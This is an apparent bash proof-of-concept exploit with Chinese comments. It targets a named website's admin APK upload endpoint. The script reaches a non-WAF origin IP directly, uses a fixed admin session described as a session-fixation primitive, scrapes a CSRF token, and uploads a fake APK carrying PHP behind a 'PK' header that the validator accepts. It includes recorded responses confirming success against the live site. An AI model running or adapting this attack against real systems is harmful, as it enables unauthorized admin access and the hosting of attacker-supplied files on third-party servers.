#!/bin/bash
# b472x.com /admin/api/upload.php（mode=local）—— 仅校验首 2 字节 PK 的"伪 APK"上传 PoC
# 结论：任意内容前置 PK\x03\x04 即通过校验，落盘 /apk/<name>_<6rand>.apk，nginx 静态原样回传（PHP 不执行）
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
H=b472x.com
IP=${1:-64.118.147.17}                    # 必须是刚执行上传的那台无 WAF origin（磁盘独立，换节点会 404）
SID=${2:-attackerfixedsid12345678}        # 管理员会话（会话固定原语）
CSRF_PAGE=${3:-apks}                      # 取 csrf 的后台页

get_csrf(){
  curl -sSk --resolve "$H:443:$IP" -A "$UA" -b "PORTAL_SID=$SID" \
    "https://$H/admin/index.php?page=$CSRF_PAGE" \
  | grep -o "__CSRF__ = '[0-9a-f]*'" | grep -o "[0-9a-f]\{32\}"
}

# 1) 构造 32 字节伪 APK：只有 PK 魔数，无任何 ZIP 结构（中央目录/EOCD 全无）
printf 'PK\x03\x04<?php echo "PWN_".md5(1); ?>' > pwn_magic.apk
od -An -c pwn_magic.apk
# 期望：P K 003 004 < ? p h p ...

CSRF=$(get_csrf)
[ -z "$CSRF" ] && { echo '[!] 会话失效或取不到 CSRF'; exit 1; }

# 2) 带会话+CSRF 上传（三字段缺一不可：mode / csrf / apk_file）
curl -sk --http1.1 --resolve "$H:443:$IP" -A "$UA" \
  -b "PORTAL_SID=$SID" -H "X-CSRF-Token: $CSRF" \
  -F 'mode=local' -F "csrf=$CSRF" \
  -F 'apk_file=@pwn_magic.apk;filename=pwn_magic.apk;type=application/vnd.android.package-archive' \
  "https://$H/admin/api/upload.php" -w '\nHTTP=%{http_code} size=%{size_download}\n'
# 成功实测：HTTP=200
# {"code":0,"msg":"上传成功","data":{"id":200,"file_name":"pwn_magic_u5a7cw.apk","size":32,"short_token":"vgh0snug"}}

# 3) 按返回的 file_name 直取，验证原样回传（不执行）
FNAME=${FNAME:-pwn_magic_u5a7cw.apk}
curl -sk --http1.1 --resolve "$H:443:$IP" -A "$UA" \
  "https://$H/apk/$FNAME" -o got.apk \
  -w 'code=%{http_code} size=%{size_download} ct=%{content_type}\n'
# 期望：code=200 size=32 ct=application/octet-stream
cmp pwn_magic.apk got.apk && echo IDENTICAL

# ---- 对照实验（证明判据是"首 2 字节 PK"，ZIP 结构并非必需）----
# true zip（stored + EOCD) 181B，尾部追加 PHP   -> 同样 {"code":0}
# deflate zip + 尾部 PHP 183B                    -> 同样 {"code":0}
# 非 PK 首字节                                  -> {"code":400,"msg":"文件不是有效的 APK（缺少 PK 头）"}
#
# ---- 实测回显原文 ----
# {"code":0,"msg":"上传成功","data":{"id":200,"file_name":"pwn_magic_u5a7cw.apk","size":32,"short_token":"vgh0snug"}}
# HTTP=200 size=119
# pwn_magic_u5a7cw.apk code=200 size=32 ct=application/octet-stream
# 0000000   P   K 003 004   <   ?   p   h   p       e   c   h   o       "
# 0000020   P   W   N   _   "   .   m   d   5   (   1   )   ;       ?   >